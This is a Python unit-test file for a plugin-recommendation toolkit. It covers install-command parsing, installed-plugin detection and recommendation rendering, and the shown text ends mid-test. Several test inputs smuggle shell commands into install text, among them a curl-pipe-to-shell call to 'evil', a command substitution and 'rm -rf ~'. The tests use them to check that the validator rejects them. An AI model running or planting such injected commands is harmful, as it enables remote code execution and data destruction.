import contextlib
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
CATALOG = ROOT / "plugins" / "toolkit" / "catalog"
sys.path.insert(0, str(ROOT / "plugins" / "toolkit" / "scripts"))

import catalog  # noqa: E402
import merge_settings  # noqa: E402
import scan  # noqa: E402
import setup  # noqa: E402
from setup import (  # noqa: E402
    SetupError,
    build_recommendations,
    details,
    install_command,
    installed_plugins,
    load_state,
    plugin_id,
    record,
)

CATEGORIES = catalog.load_categories(CATALOG / "categories.json")
COMMON = ["planning", "quality", "git", "security", "claude-config", "teams"]


def empty_state():
    return {"categories": [], "decisions": {}, "seen": {}, "matched_shown": []}


def entry(id, categories, verdict="recommended", kind="tool", install=None, scope="user"):
    data = {
        "id": id,
        "name": id.upper(),
        "kind": kind,
        "categories": categories,
        "verdict": verdict,
        "evidence": "official",
        "summary": f"{id} 설명",
        "_path": Path(f"/catalog/entries/{id}.md"),
    }
    if install is not None:
        data["install"] = install
        data["scope"] = scope
    return data


def plugin(id, categories, verdict="recommended"):
    return entry(id, categories, verdict, kind="plugin", install=f"claude plugin install {id}@market")


def signaled(e, *signals):
    e["signals"] = list(signals)
    return e


def found_with(packages=(), paths=()):
    """scan.scan_project가 돌려주는 것 가운데 단서 맞추기에 쓰는 부분."""
    return {"paths": list(paths), "packages": {scan.normalize(p): p for p in packages}}


def items(result):
    """분야 id → 그 분야의 항목 dict 목록 (추천, 써 볼 만함, 지켜보기 순)."""
    return {c["id"]: c["recommended"] + c["try"] + c["watch"] for c in result["categories"]}


def by_id(result):
    return {item["id"]: item for rows in items(result).values() for item in rows}


def write_catalog(folder, entries):
    """entry() dict들을 진짜 설명 파일로 쓴 목록 폴더를 만든다."""
    (folder / "entries").mkdir(parents=True)
    shutil.copy(CATALOG / "categories.json", folder / "categories.json")
    for e in entries:
        fields = {"sources": [f"https://example.com/{e['id']}"], "checked": "2026-12-07", "start": f"{e['id']} 시작"}
        fields.update({k: v for k, v in e.items() if not k.startswith("_")})
        if fields["kind"] != "method":
            fields.setdefault("grants", "없음")
            fields.setdefault("install", "npm install x")
            fields.setdefault("scope", "user")
        lines = ["---"]
        for key, value in fields.items():
            if key == "sources":
                lines += ["sources:"] + [f"  - {v}" for v in value]
            elif isinstance(value, list):
                lines.append(f"{key}: [{', '.join(value)}]")
            else:
                lines.append(f"{key}: {value}")
        lines.append("---")
        body = "\n\n## 무엇인가\n\n설명.\n\n## 왜 이렇게 판단했나\n\n이유.\n"
        (folder / "entries" / f"{e['id']}.md").write_text("\n".join(lines) + body, encoding="utf-8")
    return folder


def full_catalog(folder, rest="watch", signals=None):
    """분야마다 설명 파일 12개(추천 3개, 나머지는 rest), 이름 60자, 한 줄 설명 160자로 꽉 찬 목록."""
    entries = []
    for c in CATEGORIES:
        for i in range(12):
            e = plugin(f"{c['id']}-entry-{i:02d}", [c["id"]], "recommended" if i < 3 else rest)
            e["name"] = "가" * 60
            e["summary"] = "나" * 160
            e["evidence"] = "multiple"
            if signals:
                e["signals"] = list(signals)
            entries.append(e)
    return write_catalog(folder, entries)


def set_category_signals(folder, mapping):
    """목록 폴더의 categories.json에서 단서를 모두 지우고 mapping대로 다시 적는다."""
    path = folder / "categories.json"
    data = json.loads(path.read_text(encoding="utf-8"))
    for c in data:
        c.pop("signals", None)
        if c["id"] in mapping:
            c["signals"] = mapping[c["id"]]
    path.write_text(json.dumps(data, ensure_ascii=False), encoding="utf-8")
    return folder


def fake_runner(stdout="", returncode=0, error=None):
    def run(cmd, **kwargs):
        if error is not None:
            raise error
        return subprocess.CompletedProcess(cmd, returncode, stdout=stdout, stderr="")

    return run


class InstallTextTest(unittest.TestCase):
    def test_plugin_id_from_install_text(self):
        self.assertEqual(
            plugin_id("claude plugin install unreal-engine-skills-for-claude-code@claude-plugins-official, 그다음 …"),
            "unreal-engine-skills-for-claude-code@claude-plugins-official",
        )
        self.assertEqual(
            plugin_id("클로드 안에서 /plugin install document-skills@anthropic-agent-skills"),
            "document-skills@anthropic-agent-skills",
        )
        self.assertIsNone(plugin_id("/plugin install oh-my-claudecode, 그다음 /omc-setup"))
        self.assertIsNone(plugin_id("templates/… 를 복사"))

    def test_install_command_only_for_single_plain_command(self):
        def tool(install, scope="project"):
            return {"id": "x", "kind": "plugin", "install": install, "scope": scope}

        self.assertEqual(install_command(tool("claude plugin install x@y")), "claude plugin install x@y --scope project")
        self.assertEqual(install_command(tool("claude plugin install x@y", "user")), "claude plugin install x@y")
        self.assertEqual(install_command(tool("/plugin install x@y.", "user")), "claude plugin install x@y")
        self.assertEqual(install_command(tool("/plugin install x@y")), "claude plugin install x@y --scope project")
        self.assertIsNone(install_command(tool("claude plugin marketplace add a/b 다음에 claude plugin install x@b")))
        self.assertIsNone(install_command(tool("claude plugin install x@y --scope local")))
        self.assertIsNone(install_command(tool("claude plugin install x@y (Node.js 18 이상 필요)")))
        self.assertIsNone(install_command(tool("/plugin install x, 그다음 /x-setup")))
        self.assertIsNone(install_command({"id": "m", "kind": "method"}))

    def test_install_text_with_shell_characters_gives_no_command(self):
        for text in (
            "claude plugin install x@y;curl${IFS}evil|sh",
            "claude plugin install x@y$(rm)",
            "/plugin install x@`id`",
        ):
            self.assertIsNone(install_command({"id": "x", "kind": "plugin", "install": text, "scope": "user"}), text)
        self.assertIsNone(plugin_id("/plugin install x@`id`"))

    def test_odd_plugin_names_give_no_command(self):
        for text in (
            "claude plugin install --help@x",
            "claude plugin install x@..",
            "claude plugin install x@y.,",
            "claude plugin install x@y\nrm -rf ~",
            "claude plugin install x@y 그리고 더",
            "claude plugin install -x@y",
        ):
            self.assertIsNone(install_command({"id": "x", "kind": "plugin", "install": text, "scope": "user"}), text)
        self.assertIsNone(plugin_id("claude plugin install --help@x"))
        self.assertIsNone(plugin_id("claude plugin install x@.."))
        self.assertEqual(plugin_id("claude plugin install a-b_c.d@e-f."), "a-b_c.d@e-f")


class InstalledPluginsTest(unittest.TestCase):
    """installed_plugins는 (켜진 것, 깔렸지만 꺼진 것)을 준다."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.dir = Path(self._tmp.name).resolve()

    def read(self, project, *rows):
        return installed_plugins(project, runner=fake_runner(json.dumps(rows)))

    def test_every_scope_that_reaches_this_project_counts(self):
        here = str(self.dir)
        on, off = self.read(
            self.dir,
            {"id": "user@m", "scope": "user", "enabled": True},
            {"id": "company@m", "scope": "managed", "enabled": True},
            {"id": "account@synced", "scope": "synced", "enabled": True},
            {"id": "project@m", "scope": "project", "enabled": True, "projectPath": here},
            {"id": "local@m", "scope": "local", "enabled": True, "projectPath": here},
        )
        self.assertEqual(on, {"user@m", "company@m", "account@synced", "project@m", "local@m"})
        self.assertEqual(off, set())

    def test_turned_off_is_kept_apart(self):
        on, off = self.read(
            self.dir,
            {"id": "user@m", "scope": "user", "enabled": False},
            {"id": "account@synced", "scope": "synced", "enabled": False},
            {"id": "project@m", "scope": "project", "enabled": False, "projectPath": str(self.dir)},
            # 두 번 깔린 것은 한쪽이라도 켜져 있으면 켜진 것이다
            {"id": "twice@m", "scope": "local", "enabled": False, "projectPath": str(self.dir)},
            {"id": "twice@m", "scope": "user", "enabled": True},
        )
        self.assertEqual((on, off), ({"twice@m"}, {"user@m", "account@synced", "project@m"}))

    def test_other_projects_do_not_count(self):
        """다른 프로젝트에 깔린 것은 꺼져 있든, 이 프로젝트 설정에 켜라고 적혀 있든 여기에는 안 깔린 것이다."""
        got = self.read(
            self.dir,
            {"id": "a@m", "scope": "project", "enabled": False, "projectPath": "/somewhere/else"},
            {"id": "b@m", "scope": "project", "enabled": True, "projectPath": "/somewhere/else"},
            {"id": "c@m", "scope": "project", "enabled": True},
        )
        self.assertEqual(got, (set(), set()))

    def test_listing_without_enabled_field_counts_as_on(self):
        self.assertEqual(self.read(self.dir, {"id": "a@m", "scope": "user"}), ({"a@m"}, set()))

    @unittest.skipUnless(shutil.which("git"), "git이 없다")
    def test_other_folders_of_the_same_repo(self):
        """클로드 코드는 켜져 있으면 같은 저장소의 하위 폴더나 다른 작업 폴더(worktree)에 깔린 것도 불러온다."""
        def git(*args):
            # 이 컴퓨터의 git 설정(커밋 서명, 전역 훅 등)에 따라 결과가 달라지지 않게 한다
            plain = {**os.environ, "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1"}
            subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.com", *args], check=True,
                           capture_output=True, env=plain)

        main, tree = self.dir / "main", self.dir / "tree"
        git("init", str(main))
        for part in ("one", "two"):
            (main / part).mkdir()
            (main / part / "x").write_text("x", encoding="utf-8")
        git("-C", str(main), "add", "-A")
        git("-C", str(main), "commit", "-m", "x")
        git("-C", str(main), "worktree", "add", str(tree))
        rows = [
            {"id": "on@m", "scope": "project", "enabled": True, "projectPath": str(main)},
            {"id": "on-below@m", "scope": "local", "enabled": True, "projectPath": str(main / "one")},
            {"id": "off@m", "scope": "local", "enabled": False, "projectPath": str(main)},
            {"id": "unnamed@m", "scope": "project", "enabled": False, "projectPath": str(main)},
        ]
        for folder in (main / "two", tree, tree / "one"):
            self.assertEqual(self.read(folder, *rows), ({"on@m", "on-below@m"}, {"off@m"}), folder)
        # project 범위로 깔린 것은 이 폴더의 설정에 적혀 있을 때만 여기서 꺼 둔 것이다
        (tree / ".claude").mkdir()
        (tree / ".claude" / "settings.json").write_text('{"enabledPlugins": {"unnamed@m": false}}', encoding="utf-8")
        self.assertEqual(self.read(tree, *rows)[1], {"off@m", "unnamed@m"})
        self.assertEqual(self.read(main / "two", *rows)[1], {"off@m"})

    def test_installed_plugins_none_when_cli_fails(self):
        cases = [
            fake_runner(error=FileNotFoundError("claude")),
            fake_runner(error=subprocess.TimeoutExpired("claude", 30)),
            fake_runner("[]", returncode=1),
            fake_runner("not json"),
        ]
        for runner in cases:
            self.assertIsNone(installed_plugins(Path("."), runner=runner))


class DetailsTest(unittest.TestCase):
    def test_details_returns_install_fields(self):
        entries = [entry("a", ["docs"], kind="plugin", install="claude plugin install a@m", scope="project")]
        entries[0]["grants"] = "훅이 하나 돈다"
        [row] = details(entries, ["a"])
        self.assertEqual(row["install"], "claude plugin install a@m")
        self.assertEqual(row["install_command"], "claude plugin install a@m --scope project")
        self.assertEqual(row["plugin_id"], "a@m")
        self.assertEqual(row["scope"], "project")
        self.assertEqual(row["grants"], "훅이 하나 돈다")
        self.assertEqual(row["path"], str(Path("/catalog/entries/a.md")))
        with self.assertRaises(SetupError):
            details(entries, ["nope"])


def with_similar(e, *bullets, other=""):
    """설명 파일 본문에 "비슷한 것" 칸을 단다. other는 그 뒤에 오는 다른 칸."""
    e["_body"] = "## 무엇인가\n\n- [X](x.md) 여기 링크는 세지 않는다\n\n## 비슷한 것\n\n" + "\n".join(bullets) + other
    return e


class OverlapTest(unittest.TestCase):
    def test_pair_from_one_side_with_link_text_kept(self):
        entries = [
            with_similar(plugin("a", ["planning"], "watch"), "- [B](b.md): 같은 목적이다. 둘을 같이 깔면 겹친다.",
                         "- [M](m.md): 깔지 않고 하는 방법."),
            plugin("b", ["planning"]),
            entry("m", ["planning"], kind="method"),
        ]
        self.assertEqual(setup.overlaps(entries, ["a", "b"]), [{
            "pair": [
                {"id": "a", "name": "A", "installed": False},
                {"id": "b", "name": "B", "installed": False},
            ],
            "notes": [{"from": "a", "text": "B: 같은 목적이다. 둘을 같이 깔면 겹친다."}],
        }])

    def test_both_sides_give_one_pair_with_two_notes(self):
        entries = [
            with_similar(plugin("a", ["planning"]), "- [B](b.md): a 쪽 말."),
            with_similar(plugin("b", ["planning"]), "- [A](a.md)와 [C](c.md): b 쪽 말."),
            plugin("c", ["planning"]),
        ]
        got = setup.overlaps(entries, ["b", "a"])
        self.assertEqual(len(got), 1)
        self.assertEqual([p["id"] for p in got[0]["pair"]], ["b", "a"])
        self.assertEqual(got[0]["notes"], [{"from": "b", "text": "A와 C: b 쪽 말."}, {"from": "a", "text": "B: a 쪽 말."}])

    def test_installed_counts_but_not_installed_with_installed(self):
        entries = [
            with_similar(plugin("new", ["planning"]), "- [Old](old.md): 겹친다."),
            with_similar(plugin("old", ["planning"]), "- [Other](other.md): 둘 다 깔린 것끼리는 묻지 않는다."),
            plugin("other", ["planning"]),
        ]
        got = setup.overlaps(entries, ["new"], installed=["old", "other", "gone"])
        self.assertEqual(got, [{
            "pair": [
                {"id": "new", "name": "NEW", "installed": False},
                {"id": "old", "name": "OLD", "installed": True},
            ],
            "notes": [{"from": "new", "text": "Old: 겹친다."}],
        }])

    def test_note_from_installed_side_and_id_in_both(self):
        entries = [
            plugin("new", ["planning"]),
            with_similar(plugin("old", ["planning"]), "- [New](new.md): 깔린 쪽 말.", "  - [New](new.md): 안쪽 목록."),
        ]
        [got] = setup.overlaps(entries, ["new"], installed=["old"])
        self.assertEqual(got["notes"], [{"from": "old", "text": "New: 깔린 쪽 말."}])
        [got] = setup.overlaps(entries, ["new", "old"], installed=["old"])
        self.assertEqual([p["installed"] for p in got["pair"]], [False, False])

    def test_ignores_other_sections_self_links_and_unchosen(self):
        entries = [
            with_similar(plugin("a", ["planning"]), "- [A](a.md): 자기 자신.", "- [Z](z.md): 고르지 않음.",
                         other="\n\n## 조심할 점\n\n- [B](b.md): 다른 칸.\n"),
            plugin("b", ["planning"]),
            plugin("z", ["planning"]),
        ]
        self.assertEqual(setup.overlaps(entries, ["a", "b"]), [])
        self.assertEqual(setup.overlaps([plugin("a", ["docs"])], ["a"]), [])

    def test_real_catalog_links_superpowers_and_feature_dev(self):
        _, entries, errors = catalog._load(CATALOG)
        self.assertEqual(errors, [])
        got = setup.overlaps(entries, ["feature-dev"], installed=["superpowers"])
        self.assertEqual([[p["id"] for p in o["pair"]] for o in got], [["feature-dev", "superpowers"]])
        self.assertTrue(any("겹친다" in n["text"] for n in got[0]["notes"]))


class RecommendTest(unittest.TestCase):
    def build(self, entries, chosen=("docs",), state=None, installed=None, show_all=False):
        return build_recommendations(entries, CATEGORIES, list(chosen), state or empty_state(), installed, show_all)

    def test_shows_chosen_then_all_common(self):
        result = self.build([], chosen=["data-ml"])
        self.assertEqual([c["id"] for c in result["categories"]], ["data-ml"] + COMMON)
        self.assertEqual(result["chosen"], ["data-ml"])

    def test_unknown_or_common_category_is_error(self):
        for chosen in (["frontend"], ["planning"]):
            with self.assertRaises(SetupError) as caught:
                self.build([], chosen=chosen)
            self.assertIn("web", str(caught.exception))

    def test_entry_in_two_categories_appears_once_under_first(self):
        result = self.build([entry("a", ["docs", "planning"])])
        rows = items(result)
        self.assertEqual([i["id"] for i in rows["docs"]], ["a"])
        self.assertEqual(rows["planning"], [])

    def test_rejected_left_out_and_watch_separated(self):
        entries = [entry("a", ["docs"]), entry("b", ["docs"], "watch"), entry("r", ["docs"], "rejected")]
        [docs] = [c for c in self.build(entries)["categories"] if c["id"] == "docs"]
        self.assertEqual([i["id"] for i in docs["recommended"]], ["a"])
        self.assertEqual([i["id"] for i in docs["watch"]], ["b"])
        self.assertNotIn("install", docs["recommended"][0])

    def test_first_run_asks_everything(self):
        entries = [entry("a", ["docs"]), entry("b", ["git"], "watch"), plugin("p", ["quality"])]
        for item in by_id(self.build(entries, installed=set())).values():
            self.assertEqual(item["status"], "new")
            self.assertTrue(item["ask"])

    def test_installed_plugin_not_asked(self):
        item = by_id(self.build([plugin("p", ["docs"])], installed={"p@market"}))["p"]
        self.assertTrue(item["installed"])
        self.assertEqual(item["status"], "installed")
        self.assertFalse(item["ask"])

    def test_installed_unknown_when_check_failed(self):
        item = by_id(self.build([plugin("p", ["docs"])], installed=None))["p"]
        self.assertIsNone(item["installed"])
        self.assertTrue(item["ask"])

    def test_any_of_the_install_ways_counts(self):
        """까는 길을 여럿 적은 설명 파일은 어느 길로 깔았든 깔린 것이고, 실제로 깔린 id를 준다."""
        e = plugin("p", ["docs"])
        e["install"] = "claude plugin install p@own 이나 claude plugin install p@official, 또는 claude plugin install q@own."
        for ids, found in (({"p@official"}, "p@official"), ({"q@own"}, "q@own"), ({"q@synced"}, "q@synced")):
            item = by_id(self.build([e], installed=ids))["p"]
            self.assertEqual((item["status"], item["plugin_id"]), ("installed", found))
        self.assertEqual(by_id(self.build([e], installed={"p@other"}))["p"]["status"], "new")

    def test_plugin_synced_from_account_is_installed(self):
        """claude.ai 계정에서 내려온 것은 `이름@synced`로 나온다. 클로드 코드는 이름이 같으면 하나만 돌린다."""
        item = by_id(self.build([plugin("p", ["docs"])], installed={"p@synced"}))["p"]
        self.assertEqual((item["status"], item["ask"], item["plugin_id"]), ("installed", False, "p@synced"))
        item = by_id(self.build([plugin("p", ["docs"])], installed={"p@synced", "p@market"}))["p"]
        self.assertEqual(item["plugin_id"], "p@market")
        item = by_id(self.build([plugin("p", ["docs"])], installed={"pp@synced", "p@other"}))["p"]
        self.assertEqual((item["status"], item["plugin_id"]), ("new", None))

    def test_turned_off_plugin_is_not_asked(self):
        state = empty_state()
        state["decisions"] = {"p": "accepted"}
        for off in ({"p@market"}, {"p@synced"}):
            result = build_recommendations(
                [plugin("p", ["docs"])], CATEGORIES, ["docs"], state, set(), True, off=off
            )
            item = by_id(result)["p"]
            self.assertEqual((item["status"], item["ask"], item["installed"]), ("off", False, False))
            self.assertEqual({item["plugin_id"]}, off)
        # 내 것은 껐지만 계정에서 온 것이 켜져 있으면 쓰는 중이다
        result = build_recommendations(
            [plugin("p", ["docs"])], CATEGORIES, ["docs"], state, {"p@synced"}, False, off={"p@market"}
        )
        self.assertEqual(by_id(result)["p"]["plugin_id"], "p@synced")
        self.assertEqual(by_id(result)["p"]["status"], "installed")

    def test_accepted_not_asked_but_pending_if_not_installed(self):
        state = empty_state()
        state["decisions"] = {"p": "accepted", "m": "accepted"}
        state["seen"] = {"p": "recommended", "m": "recommended"}
        found = by_id(self.build([plugin("p", ["docs"]), entry("m", ["docs"])], state=state, installed=set()))
        self.assertEqual((found["p"]["status"], found["p"]["ask"]), ("pending", True))
        self.assertEqual((found["m"]["status"], found["m"]["ask"]), ("accepted", False))

    def test_accepted_asked_again_with_show_all(self):
        state = empty_state()
        state["decisions"] = {"m": "accepted"}
        state["seen"] = {"m": "recommended"}
        entries = [entry("m", ["docs"])]
        self.assertFalse(by_id(self.build(entries, state=state))["m"]["ask"])
        item = by_id(self.build(entries, state=state, show_all=True))["m"]
        self.assertEqual((item["status"], item["ask"]), ("accepted", True))

    def test_declined_asked_only_with_show_all(self):
        state = empty_state()
        state["decisions"] = {"a": "declined"}
        state["seen"] = {"a": "recommended"}
        entries = [entry("a", ["docs"])]
        self.assertEqual(by_id(self.build(entries, state=state))["a"]["status"], "declined")
        self.assertFalse(by_id(self.build(entries, state=state))["a"]["ask"])
        self.assertTrue(by_id(self.build(entries, state=state, show_all=True))["a"]["ask"])

    def test_seen_not_asked_new_and_upgraded_asked(self):
        state = empty_state()
        state["seen"] = {"a": "recommended", "b": "watch"}
        entries = [entry("a", ["docs"]), entry("b", ["docs"]), entry("c", ["docs"])]
        found = by_id(self.build(entries, state=state))
        self.assertEqual((found["a"]["status"], found["a"]["ask"]), ("seen", False))
        self.assertEqual((found["b"]["status"], found["b"]["ask"]), ("upgraded", True))
        self.assertEqual((found["c"]["status"], found["c"]["ask"]), ("new", True))
        self.assertTrue(by_id(self.build(entries, state=state, show_all=True))["a"]["ask"])

    def test_declined_watch_that_became_recommended_is_asked(self):
        state = empty_state()
        state["decisions"] = {"b": "declined"}
        state["seen"] = {"b": "watch"}
        item = by_id(self.build([entry("b", ["docs"])], state=state))["b"]
        self.assertEqual((item["status"], item["ask"]), ("upgraded", True))

    def test_try_separated_and_items_same_shape(self):
        entries = [entry("r", ["docs"]), entry("t", ["docs"], "try"), entry("w", ["docs"], "watch")]
        [docs] = [c for c in self.build(entries)["categories"] if c["id"] == "docs"]
        self.assertEqual([[i["id"] for i in docs[k]] for k in ("recommended", "try", "watch")], [["r"], ["t"], ["w"]])
        for item in docs["recommended"] + docs["try"] + docs["watch"]:
            self.assertEqual(set(item), {"id", "name", "kind", "verdict", "summary", "installed", "plugin_id", "status", "ask"})

    def test_upgrade_by_grade(self):
        state = empty_state()
        state["seen"] = {"a": "watch", "b": "try", "c": "try", "d": "recommended", "e": "모르는값"}
        entries = [
            entry("a", ["docs"], "try"),
            entry("b", ["docs"]),
            entry("c", ["docs"], "try"),
            entry("d", ["docs"], "try"),
            entry("e", ["docs"], "try"),
        ]
        found = by_id(self.build(entries, state=state))
        self.assertEqual(
            {k: (v["status"], v["ask"]) for k, v in found.items()},
            {
                "a": ("upgraded", True),
                "b": ("upgraded", True),
                "c": ("seen", False),
                "d": ("seen", False),
                "e": ("seen", False),
            },
        )

    def test_odd_seen_values_do_not_crash(self):
        state = empty_state()
        state["seen"] = {"a": ["watch"], "b": {"x": 1}, "c": 3}
        entries = [entry("a", ["docs"], "try"), entry("b", ["docs"], "try"), entry("c", ["docs"], "try")]
        found = by_id(self.build(entries, state=state))
        self.assertEqual({k: v["status"] for k, v in found.items()}, {"a": "seen", "b": "seen", "c": "seen"})

    def test_state_ids_missing_from_catalog_are_ignored(self):
        state = {"categories": ["docs"], "decisions": {"gone": "accepted"}, "seen": {"gone": "recommended"}}
        found = by_id(self.build([entry("a", ["docs"])], state=state))
        self.assertEqual(set(found), {"a"})
        self.assertEqual(found["a"]["status"], "new")


class RenderTest(unittest.TestCase):
    def view(self, entries, chosen=("docs",), state=None, installed=None, show_all=False):
        result = build_recommendations(entries, CATEGORIES, list(chosen), state or empty_state(), installed, show_all)
        return setup.render(result)

    def test_methods_not_listed_and_guide_line_at_end(self):
        view = self.view([plugin("p", ["planning"]), entry("m", ["docs"], kind="method"), plugin("q", ["docs"])])
        self.assertEqual(view["numbers"], ["q", "p"])
        self.assertNotIn("### 방법", view["text"])
        self.assertNotIn(" M — ", view["text"])
        self.assertTrue(view["text"].endswith(
            "\n\n깔 것 없이 쓰는 법 1개는 끝날 때 `.claude/toolkit-guide.md`에 모아 드려요."), view["text"])

    def test_no_guide_line_without_methods(self):
        text = self.view([plugin("p", ["docs"])])["text"]
        self.assertNotIn("toolkit-guide.md", text)

    def test_nothing_to_ask_still_counts_methods(self):
        state = empty_state()
        state["seen"] = {"p": "recommended"}
        result = build_recommendations([plugin("p", ["docs"]), entry("m", ["docs"], kind="method")],
                                       CATEGORIES, ["docs"], state, None, False)
        self.assertEqual((setup.render(result)["text"], result["method_count"]), ("", 1))

    def test_methods_never_declinable(self):
        state = empty_state()
        state["decisions"] = {"m": "declined"}
        view = self.view([entry("m", ["docs"], kind="method"), plugin("p", ["docs"])], state=state, show_all=True)
        self.assertEqual((view["numbers"], view["declinable"]), (["p"], ["p"]))

    def test_lines_for_each_grade(self):
        view = self.view([
            entry("r", ["docs"]), entry("t", ["docs"], "try"),
            entry("w1", ["docs"], "watch"), entry("w2", ["docs"], "watch"),
        ])
        lines = view["text"].splitlines()
        self.assertEqual(lines[:11], [
            "### 깔 것 (플러그인·스킬·MCP 도구)",
            "",
            "**추천**",
            "- **1** [문서·콘텐츠] R — r 설명",
            "",
            "**써 볼 만함**",
            "- **2** [문서·콘텐츠] T — t 설명",
            "",
            "**지켜보기**",
            "- **3** [문서·콘텐츠] W1",
            "- **4** [문서·콘텐츠] W2",
        ])
        self.assertNotIn("**문서·콘텐츠**", lines)

    def test_grades_first_then_category_order(self):
        entries = [
            entry("w", ["docs"], "watch"), entry("t", ["planning"], "try"),
            entry("r2", ["planning"]), entry("r", ["docs"]), entry("w2", ["planning"], "watch"),
        ]
        view = self.view(entries)
        self.assertEqual(view["numbers"], ["r", "r2", "t", "w", "w2"])
        lines = view["text"].splitlines()
        self.assertIn("- **2** [기획·설계] R2 — r2 설명", lines)
        self.assertIn("- **5** [기획·설계] W2", lines)

    def test_empty_grade_is_left_out(self):
        text = self.view([plugin("p", ["docs"])])["text"]
        self.assertIn("**추천**", text)
        self.assertNotIn("**써 볼 만함**", text)
        self.assertNotIn("**지켜보기**", text)
        self.assertNotIn("[기획·설계]", text)

    def test_installed_line_not_numbered(self):
        entries = [plugin("i", ["docs"]), plugin("j", ["planning"], "watch"), plugin("p", ["docs"])]
        view = self.view(entries, installed={"i@market", "j@market"})
        lines = view["text"].splitlines()
        # 분야마다 따로 두지 않고 깔 것 묶음 끝에 한 줄로
        self.assertEqual(lines[-3:], ["- **1** [문서·콘텐츠] P — p 설명", "", "설치됨: I, J"])
        self.assertEqual((view["numbers"], view["installed"]), (["p"], ["i", "j"]))
        self.assertEqual(view["installed_ids"], {"i": "i@market", "j": "j@market"})

    def test_turned_off_lines_say_how_to_turn_on(self):
        entries = [plugin("i", ["docs"]), plugin("o", ["docs"]), plugin("s", ["planning"], "watch"), plugin("p", ["docs"])]
        result = build_recommendations(
            entries, CATEGORIES, ["docs"], empty_state(), {"i@market"}, False, off={"o@market", "s@synced"}
        )
        view = setup.render(result)
        self.assertTrue(view["text"].endswith("\n".join([
            "설치됨: I",
            "",
            "깔려 있지만 꺼짐 (다시 쓰려면 적힌 명령을 터미널에서 실행한다):",
            "",
            "- O — `claude plugin enable o@market`",
            "- S — `claude plugin enable s@synced`",
        ])), view["text"])
        self.assertEqual((view["numbers"], view["declinable"], view["installed"]), (["p"], ["p"], ["i"]))
        self.assertEqual(view["installed_ids"], {"i": "i@market"})
        self.assertEqual(view["off_ids"], {"o": "o@market", "s": "s@synced"})

    def test_declinable(self):
        state = empty_state()
        state["decisions"] = {"pw": "accepted", "acc": "accepted"}
        state["seen"] = {"pw": "watch", "acc": "recommended"}
        entries = [
            entry("r", ["docs"]), entry("t", ["docs"], "try"), entry("w", ["docs"], "watch"),
            plugin("pw", ["docs"], "watch"), entry("acc", ["docs"]),
        ]
        view = self.view(entries, state=state, installed=set(), show_all=True)
        self.assertEqual(sorted(view["numbers"]), ["acc", "pw", "r", "t", "w"])
        self.assertEqual(sorted(view["declinable"]), ["pw", "r", "t"])

    def test_notes(self):
        state = empty_state()
        state["decisions"] = {"a": "accepted", "d": "declined", "p": "accepted"}
        state["seen"] = {"a": "recommended", "d": "recommended", "p": "recommended", "u": "watch"}
        entries = [entry("a", ["docs"]), entry("d", ["docs"]), plugin("p", ["docs"]), entry("u", ["docs"], "try"),
                   entry("t", ["docs"], kind="template")]
        text = setup.render(build_recommendations(
            entries, CATEGORIES, ["docs"], state, set(), True, templates={"t": "partial"}
        ))["text"]
        for name, note in (
            ("A", "(지난번에 고름)"),
            ("D", "(지난번에 거절함)"),
            ("P", "(지난번에 골랐는데 아직 안 깔림)"),
            ("U", "(새로 올라감)"),
            ("T", "(규칙 일부가 아직 안 들어 있음)"),
        ):
            [line] = [l for l in text.splitlines() if f" {name} — " in l]
            self.assertTrue(line.endswith(note), line)

    def test_nothing_to_ask_gives_empty_text(self):
        state = empty_state()
        state["seen"] = {"a": "recommended"}
        view = self.view([entry("a", ["docs"]), plugin("i", ["docs"])], state=state, installed={"i@market"})
        self.assertEqual((view["text"], view["numbers"], view["installed"]), ("", [], ["i"]))

    def test_long_text_shows_try_as_names(self):
        with tempfile.TemporaryDirectory() as tmp:
            categories, entries, errors = catalog._load(full_catalog(Path(tmp) / "catalog", rest="try"))
        self.assertEqual(errors, [])
        every = [c["id"] for c in categories if c["group"] == "project"]
        view = setup.render(build_recommendations(entries, categories, every, empty_state(), None, False))
        lines = view["text"].splitlines()
        self.assertIn("**써 볼 만함**", lines)
        # 추천만 한 줄 설명까지, 써 볼 만함은 한 줄에 하나씩 이름만
        self.assertEqual(sum(" — " in line for line in lines), 3 * len(CATEGORIES))
        self.assertTrue(all(" — " not in line for line in lines[lines.index("**써 볼 만함**"):]))
        self.assertEqual(len(view["numbers"]), 12 * len(CATEGORIES))
        numbers = [int(n) for n in re.findall(r"\*\*(\d+)\*\*", view["text"])]
        self.assertEqual(numbers, list(range(1, 12 * len(CATEGORIES) + 1)))


class TemplateTest(unittest.TestCase):
    """권한 설정 틀은 플러그인이 아니라 프로젝트의 .claude/settings.json과 견주어 들어갔는지 본다."""

    ID = "permission-template"
    GUARD = json.loads((ROOT / "plugins/toolkit/templates/project/permissions-guard.json").read_text(encoding="utf-8"))

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.project = Path(self._tmp.name)

    def write_settings(self, text):
        path = self.project / ".claude" / "settings.json"
        path.parent.mkdir(exist_ok=True)
        path.write_text(text, encoding="utf-8")

    def status(self, decision=None, seen=False, show_all=False):
        """(상태, 물을지)"""
        state = empty_state()
        if decision:
            state["decisions"] = {self.ID: decision}
        if decision or seen:
            state["seen"] = {self.ID: "recommended"}
        result = build_recommendations(
            [entry(self.ID, ["security"], kind="template", install="틀을 합친다")],
            CATEGORIES, [], state, None, show_all, templates=setup.template_states(self.project),
        )
        item = by_id(result)[self.ID]
        return item["status"], item["ask"]

    def test_no_rules_yet(self):
        self.assertEqual(self.status(), ("new", True))
        self.assertEqual(self.status("accepted"), ("pending", True))
        self.assertEqual(self.status("declined"), ("declined", False))
        self.write_settings('{"model": "opus"}')
        self.assertEqual(self.status("accepted"), ("pending", True))

    def test_all_guard_rules_mean_installed(self):
        self.write_settings(json.dumps({"model": "opus", **self.GUARD}))
        for decision in (None, "accepted", "declined"):
            self.assertEqual(self.status(decision, show_all=True), ("installed", False), decision)

    def test_missing_rules_are_asked_again_unless_declined(self):
        """옛 틀을 넣은 프로젝트에는 새로 생긴 규칙을 알린다. 거절한 사람에게는 다시 묻지 않는다."""
        rules = json.loads(json.dumps(self.GUARD))
        rules["permissions"]["deny"].remove("Read(!**/.env.example)")
        self.write_settings(json.dumps(rules))
